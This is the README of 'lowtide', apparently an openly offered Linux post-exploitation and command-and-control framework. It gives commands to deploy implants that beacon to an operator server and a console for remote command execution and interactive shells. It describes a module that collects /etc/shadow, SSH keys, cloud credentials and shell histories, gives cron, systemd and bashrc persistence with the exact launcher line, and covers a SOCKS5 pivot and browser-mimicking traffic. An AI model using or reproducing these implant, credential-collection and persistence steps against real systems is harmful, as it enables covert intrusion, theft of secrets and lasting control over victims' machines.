<div align="center">
  <img src="assets/banner-dark.svg" alt="lowtide" width="100%">
</div>

<br>

**lowtide** is a compact Linux post-exploitation framework. One Go binary is server, agent and operator console at once: beacon over sealed HTTP long-poll, per-agent keys, out-of-band result push, task modules, chunked file transfer, interactive PTY shell, persistence, recon, credential collection and a SOCKS5 pivot. No third-party libraries, no runtime dependencies.

[Português](README.pt-BR.md)

---

## Quickstart

```bash
# 1. build
go build -o lowtide .
# or: make build

# 2. master key (keep it secret, never commit it)
./lowtide genkey --out lowtide.key

# 3. server
./lowtide server --listen 127.0.0.1:8433 --key lowtide.key --audit audit.jsonl

# 4. agent on the target: pass the master key and an id; the agent derives its own key
./lowtide agent --server http://10.0.0.5:8433 --key lowtide.key --id web01

# 5. operator console
./lowtide op --server http://127.0.0.1:8433 --key lowtide.key
```

```
lowtide> agents
  # ID                 HOST                 USER     OS/ARCH       LAST      STATE  Q
 1  web01-a1b2         web01                www-data linux/amd64   2s        online 0

lowtide> use web01
selected web01-a1b2 (web01 www-data@linux/amd64)

lowtide[web01]> run id; uname -sr
uid=1000(www-data) gid=1000(www-data) groups=1000(www-data)
Linux 6.12.121-amd64

lowtide[web01]> shell
[pty shell via web01-a1b2 — Ctrl-] detaches]
www-data@web01:/tmp$ sudo -l
```

---

## Architecture

```
                      ┌──────────────────────────────────────────────┐
                      │              lowtide server                  │
  operator console ──►│  /v1/op/*    agent registry, task queue,     │
  (sealed, optional   │              result store + waiters,         │
   bearer token)      │              tunnel / pty frame mux           │
                      │  /v1/agent/* beacon long-poll, result push,  │
                      │              tunnel I/O                      │
                      └───────────────────┬──────────────────────────┘
                                          │ HTTP(S), AES-256-GCM, per-agent derived key
                        ┌─────────────────┴──────────────────┐
                        ▼                                    ▼
                 agent A (own key, beacon)            agent B (own key, beacon)
                 tasks in goroutines                   tasks in goroutines
                 result push goroutine                 result push goroutine
                 tunnel broker ◄──► socks5 / pty       tunnel broker
```

| Component | Role | Talks to |
|-----------|------|----------|
| `lowtide server` | agent registry, task queue, result store (TTL), waiters, tunnel/PTY multiplexer, JSONL audit | agents and operator |
| `lowtide agent` | long-poll beacon, task dispatch, modules, result push, tunnel broker, PTY | server only (outbound) |
| `lowtide op` | REPL, encrypted API client, local SOCKS5 listener, PTY driver | server only |
| `lowtide pack` | builds an agent with server URL, agent id and the derived agent key embedded | — |
| `lowtide genkey` | writes a 32-byte master key (hex, mode 0600) | — |

The agent never listens. It holds one outbound HTTP request open (`POST /v1/agent/beacon`, default 20 s); the server answers the moment a task is queued, so command dispatch is one round-trip. **Results do not ride the beacon**: the agent runs each task in a goroutine and pushes the finished result immediately to `POST /v1/agent/result`, waking the waiting operator. Results the operator has not collected yet are kept in memory for 5 minutes (256 per agent max).

---

## Console commands

| Command | Effect |
|---------|--------|
| `agents` | list registered agents with last-seen state and queued tasks |
| `use <id\|#n>` | select an agent by exact id, id prefix or list index |
| `info` | selected agent details |
| `run <cmd>` | `/bin/sh -c` on the agent (60 s default, output capped at 1 MiB per stream) |
| `shell [program]` | interactive PTY shell (default `$SHELL`, `/bin/bash` or `/bin/sh`); `Ctrl-]` detaches, window resizes are forwarded |
| `sysinfo` | kernel, os-release, memory, uptime, interfaces, default route, listen sockets |
| `ps [filter]` | `/proc` process list, optional substring filter |
| `ls <path>` | ls-style listing with mtime and symlink targets |
| `cat <path>` | text file; binary content is flagged, base64 kept in result data |
| `get <remote> [local]` | chunked download (512 KiB chunks), whole-file sha256 verified |
| `put <local> <remote>` | chunked upload via `<path>.ltpart` + atomic rename (`--mode 0755`) |
| `rm [-r] <path>` | remove file or tree |
| `recon` | uid, sudo rights, SUID/SGID, file caps, cron, writable paths, ssh files, env secrets |
| `creds` | env secrets, `/etc/shadow`, ssh keys, cloud configs, netrc, git/docker/kube configs, shell histories |
| `persist <install\|remove\|status>` | `--method cron\|systemd\|bashrc --name NAME` |
| `socks <port> \| socks stop` | local SOCKS5 proxy bound to 127.0.0.1 through the selected agent |
| `sleep <dur>` | change the agent's long-poll hold time |
| `kill` | agent flushes its final result and exits |
| `exit` | leave the console |

---

## Task modules

| Type | Args | Returns |
|------|------|---------|
| `exec` | `cmd`, `timeout` | stdout, stderr, exit code in `data.exit` |
| `sysinfo` | — | formatted system summary |
| `ps` | — | process table |
| `ls` | `path` | listing + structured entries |
| `cat` | `path`, `max` (2 MiB default, 8 MiB cap) | text or base64 |
| `getmeta` | `path` | size, mode, mtime and whole-file sha256 |
| `get` | `path`, `offset`, `size` (≤ 1 MiB) | chunk of the file: `data` (base64), `offset`, `n`, `size`, `eof` |
| `putchunk` | `path`, `name`, `offset`, `data` (base64), `mode`, `start`, `final` | offset written; on `final`: `size` + `sha256` of the assembled file |
| `rm` | `path`, `recursive` | — |
| `recon` | — | text triage report |
| `creds` | — | text artifact dump (256 KiB output cap, 8 KiB per file) |
| `persist` | `op` (`install`/`remove`/`status`), `method`, `name` | artifact status lines |
| `sleep` | `duration` | new wait value |
| `kill` | — | agent terminates |
| `tunnel_open` | internal (`tunnel_id`, `host`, `port`; plus `shell`, `term`, `cols`, `rows` when `host` is `pty`) | dials a TCP target or starts a PTY bridge |

Operator-side transfer behaviour: `get` first fetches `getmeta` (sha256 of the whole file), then pulls 512 KiB chunks, verifies size and sha256, and only then renames `<local>.ltpart` into place. `put` streams the local file in 512 KiB chunks; the agent appends at the exact offset into `<remote>.ltpart`, rejects gaps, and on the final chunk fsyncs, chmods, hashes and renames; the operator compares the returned sha256 with its own. Files of any size are limited only by disk; there is no fixed 32 MiB cap.

---

## Interactive PTY shell

`shell [program]` requests a tunnel with the sentinel host `pty`. The agent allocates a pseudo-terminal (`/dev/ptmx` + `/dev/pts/N`), starts the shell in a new session with the PTY as controlling terminal, and bridges the master side over the tunnel frame channel:

| Frame `kind` | Direction | Payload |
|--------------|-----------|---------|
| `data` | both | stdin bytes toward the PTY, stdout/stderr bytes back |
| `resize` | operator → agent | `cols`, `rows` (TIOCSWINSZ on the PTY) |
| `eof` | operator → agent | sends `^D` to the line discipline |
| `close` / tunnel close | server → agent | SIGHUP then SIGKILL to the shell's process group |

The console puts the local terminal in raw mode, forwards keystrokes and window size changes, and restores the terminal when the remote shell exits or when the operator presses `Ctrl-]`. Because the remote side is a real PTY, `sudo -S`, `su`, `ssh`, `less`, full-screen editors and REPLs work as in a local terminal. `shell` requires an interactive stdin (a pipe or script cannot use it).

---

## Wire protocol

Every HTTP body is a JSON envelope:

```json
{ "v": "0.2.0", "id": "web01-a1b2", "t": 1766191234, "n": "<base64 12-byte nonce>", "d": "<base64 ciphertext+tag>" }
```

- Cipher: AES-256-GCM. Nonce: fresh random 12 bytes per message.
- `id` is the agent id on `/v1/agent/*` endpoints and empty on `/v1/op/*`. `t` is a unix timestamp.
- Additional authenticated data: `lowtide|<label>|<id>|<t>`, so id, label and timestamp are authenticated along with the ciphertext and cannot be tampered with.
- Key hierarchy:
  - **Operator key space** = the master key. Direction key: `HMAC-SHA256(master, "lowtide/op")`, label `op`.
  - **Agent key space** = `AK = HMAC-SHA256(master, "lowtide/agent/" + agent_id)`. Directions: `HMAC-SHA256(AK, "lowtide/a2s")` (agent → server, label `a2s`) and `HMAC-SHA256(AK, "lowtide/s2a")` (server → agent, label `s2a`).
- Freshness: envelopes whose `t` differs from server time by more than ±10 minutes are rejected.
- Replay: the server remembers every accepted `(id, nonce)` for 15 minutes and rejects duplicates. Envelope decryption happens first, so forged envelopes cannot pollute the replay cache.

| Endpoint | Method | Sealed body | Long-poll |
|----------|--------|-------------|-----------|
| `/healthz` | GET | — | no |
| `/v1/agent/beacon` | POST | beacon + wait → tasks | up to `wait` (20 s) |
| `/v1/agent/result` | POST | finished results → acked task ids | no |
| `/v1/agent/tunnel/up` | POST | tunnel frame → ack | no |
| `/v1/agent/tunnel/down` | POST | tunnel poll → frame | up to `wait` (20 s) |
| `/v1/op/agents` | POST | agent summaries | no |
| `/v1/op/task` | POST | queue task → task id | no |
| `/v1/op/result` | POST | await result (checks the 5-minute store first) | up to `wait` (60 s) |
| `/v1/op/tunnel/open` | POST | create tunnel / PTY, queue task | no |
| `/v1/op/tunnel/send` | POST | frame toward agent | no |
| `/v1/op/tunnel/recv` | POST | frame from agent | up to `wait` (25 s) |
| `/v1/op/tunnel/close` | POST | tear down tunnel | no |

Operator endpoints accept `Authorization: Bearer <token>` when the server runs with `--token` (or `LOWTIDE_TOKEN`); the comparison is constant-time. TLS: `--tls-cert` / `--tls-key` on the server; clients pin the server by the SHA-256 of its DER certificate with `--tls-fingerprint <64 hex>` (or skip verification with `--insecure`, or use a CA-signed certificate normally). Agent HTTP footprint defaults to a common browser User-Agent (override with `--ua`), and proxy environment variables can be ignored with `--no-proxy`.

Audit trail (`--audit file.jsonl`) appends one JSON object per event: `agent_new`, `task`, `result`, `tunnel_open`, `auth_fail` (with the reason: bad envelope, authentication failed, stale envelope, replay, operator token).

---

## Persistence

`persist install --method <m> --name <n>` copies the running agent binary to `/usr/lib/<n>/<n>` (root) or `~/.local/share/<n>/<n>` (user), writes the agent's **derived** key next to it as `<n>.key` (0600) and registers a launcher. The launcher passes `--agent-key-file` and the current `--id`, so the restarted agent keeps a stable identity and never needs the master key:

```
'/usr/lib/<n>/<n>' agent --server '<url>' --agent-key-file '/usr/lib/<n>/<n>.key' --id '<agent-id>' --quiet
```

| Method | Root | Unprivileged user |
|--------|------|-------------------|
| `cron` | `/etc/cron.d/<n>` with `@reboot root ...` | `crontab -` line `@reboot ... #lt:<n>` |
| `systemd` | `/etc/systemd/system/<n>.service`, `systemctl enable --now` | `~/.config/systemd/user/<n>.service`, `systemctl --user enable --now` |
| `bashrc` | line in `~/.bashrc`: `( setsid ... & ) #lt:<n>` | same |

Every artifact carries the marker `#lt:<name>`; `persist remove` deletes the unit/cron file or strips marked lines, stops/disables the unit, and removes the copied binary and key. `persist status` reports which pieces are present.

---

## Pivot (SOCKS5)

```
curl --socks5-hostname 127.0.0.1:1080 http://10.10.0.20:8080/secret
        │
        ▼
 operator: 127.0.0.1:1080 SOCKS5  ── POST /v1/op/tunnel/{open,send,recv} ──► server
                                                                               │ task tunnel_open
                                                                               ▼
                                                        agent dials 10.10.0.20:8080
                                                        read/write chunks via /v1/agent/tunnel/{up,down}
```

`socks <port>` starts a local listener bound to 127.0.0.1, accepts SOCKS5 CONNECT (no auth, IPv4/domain/IPv6), opens a server tunnel for the requested host:port and pumps 32 KiB chunks in both directions. The agent side supports TCP half-close: when the local client shuts down its write side, the agent forwards the EOF with `CloseWrite` and keeps reading the remote response. `socks stop` closes every proxy started in that session, and exiting the console does the same. One tunnel exists per SOCKS5 connection.

---

## Packed implants

```bash
./lowtide pack --server https://10.0.0.5:8433 --key lowtide.key --id web01 -o agent.bin
```

`pack` derives `AK = HMAC-SHA256(master, "lowtide/agent/" + id)` and rebuilds the binary with `main.embedServer`, `main.embedID` and `main.embedKey` (the derived key) via `-ldflags`. **The master key is never embedded** (`grep -c <master hex> agent.bin` is 0). The resulting file starts an agent when executed with no arguments; flags still override the embedded values. A captured implant exposes one agent's key — not the operator key and not any other agent's channel.

---

## Security model

- Every agent has its own key derived from the master key and the agent id. The agent binary holds only that derived key; the master key stays on the server and the operator workstation. A captured implant or a compromised endpoint cannot decrypt other agents' traffic, cannot impersonate the operator API, and cannot forge results or beacons for a different agent id.
- Envelope replay: timestamps are authenticated in the AAD and checked against a ±10 minute window; accepted nonces are remembered for 15 minutes and rejected on reuse. Capturing and re-sending a request returns 403.
- Operator API protection outside the key: bind to 127.0.0.1 (default), `--token` for a bearer check (constant-time), optional TLS with certificate pinning (`--tls-fingerprint`).
- Server state (agents, pending tasks, uncollected results, tunnels) lives in memory. After a restart, agents re-register on their next beacon; queued tasks and results in flight are lost. Uncollected results expire after 5 minutes and are capped at 256 per agent.
- No forward secrecy and no automatic key rotation. To rotate, generate a new master key, restart the server and re-pack/re-deploy agents (their derived keys change with the master).
- One operator at a time is assumed. Result waiters are keyed per task id, so concurrent consoles do not steal each other's results, but there is no operator session tracking.
- PTY sessions run the shell as the agent's user; closing or detaching sends SIGHUP to the shell's process group and SIGKILL two seconds later. Children that escape the session (setsid) are not tracked.

---

## Limits

- **Linux only.** Modules read `/proc`, use `syscall.Getxattr`, `syscall.Uname`, PTY ioctls and POSIX paths.
- **PTY shell** requires an interactive terminal on the operator side and a usable `/dev/ptmx` on the agent. `run` remains a stateless `/bin/sh -c` per task with output delivered when the command ends (or its timeout expires); large output is truncated at 1 MiB per stream.
- **Chunked transfers**: `getmeta` hashes the whole file on the agent before a download starts (cost on multi-gigabyte files). Each chunk is one request/response round-trip (512 KiB), so throughput is request-bound, not link-bound. A download that fails midway leaves `<local>.ltpart` and restarts from zero next time; uploads resume from the partial file only if the operator restarts the same `put` with the same path (the agent rejects offset gaps).
- **Long-poll cadence.** Task dispatch wakes the beacon immediately; results are pushed immediately on completion. A `sleep` task raises the beacon hold time; a very short hold means more requests. An agent that has not been seen for `max(45 s, wait + 15 s)` is shown offline.
- **`recon`, `creds`, `sysinfo` are best-effort text parsers** of `/proc`, `/etc` and home directories; unreadable files are reported, not forced. `creds` stops at 256 KiB total and 8 KiB per file.
- **Persistence activation** for `systemd` depends on a live systemd on the target; if `systemctl enable --now` fails the unit file remains in place and the error is shown. The copied binary and derived key file are visible on disk.
- **SOCKS5 supports CONNECT only** (no BIND, no UDP associate, no authentication negotiation). Each chunk is one HTTP request, so bulk throughput is request-bound.
- **Packing requires Go on the build host** and embeds the derived agent key in the artifact (treat the binary as a credential for that one agent).
- **Clock skew**: an agent whose clock is more than 10 minutes off the server clock cannot authenticate until corrected.

---

## Repository layout

```
main.go                    CLI: genkey, server, agent, op, pack
internal/proto/proto.go    envelopes, key derivation, replay/freshness helpers, TLS pinning, message types
internal/server/server.go  HTTP handlers, agent registry, task queue, result store, tunnels/PTY mux, audit
internal/agent/agent.go    beacon loop, per-agent request sealing, result push queue
internal/agent/exec.go     shell execution with capped buffers
internal/agent/files.go    ls, cat, getmeta, chunked get/putchunk, rm
internal/agent/sysinfo.go  uname, os-release, memory, interfaces, sockets, ps
internal/agent/recon.go    privilege and exposure triage, credential collection
internal/agent/persist.go  cron, systemd, bashrc launchers (derived key + stable id)
internal/agent/tunnel.go   TCP tunnel broker with half-close
internal/agent/pty.go      PTY allocation, shell session, resize, process-group cleanup
internal/op/op.go          encrypted operator API client
internal/op/repl.go        operator console
internal/op/shell.go       local raw terminal, PTY session bridge
internal/op/transfer.go    chunked get/put with sha256 verification
internal/op/socks.go       local SOCKS5 listener
assets/banner-dark.svg     README header
```

Build with `make build` (host) or `make cross` (static linux/amd64 + linux/arm64 in `dist/`). Requires Go 1.22+. `make vet` runs `go vet ./...`.

---

## License

MIT
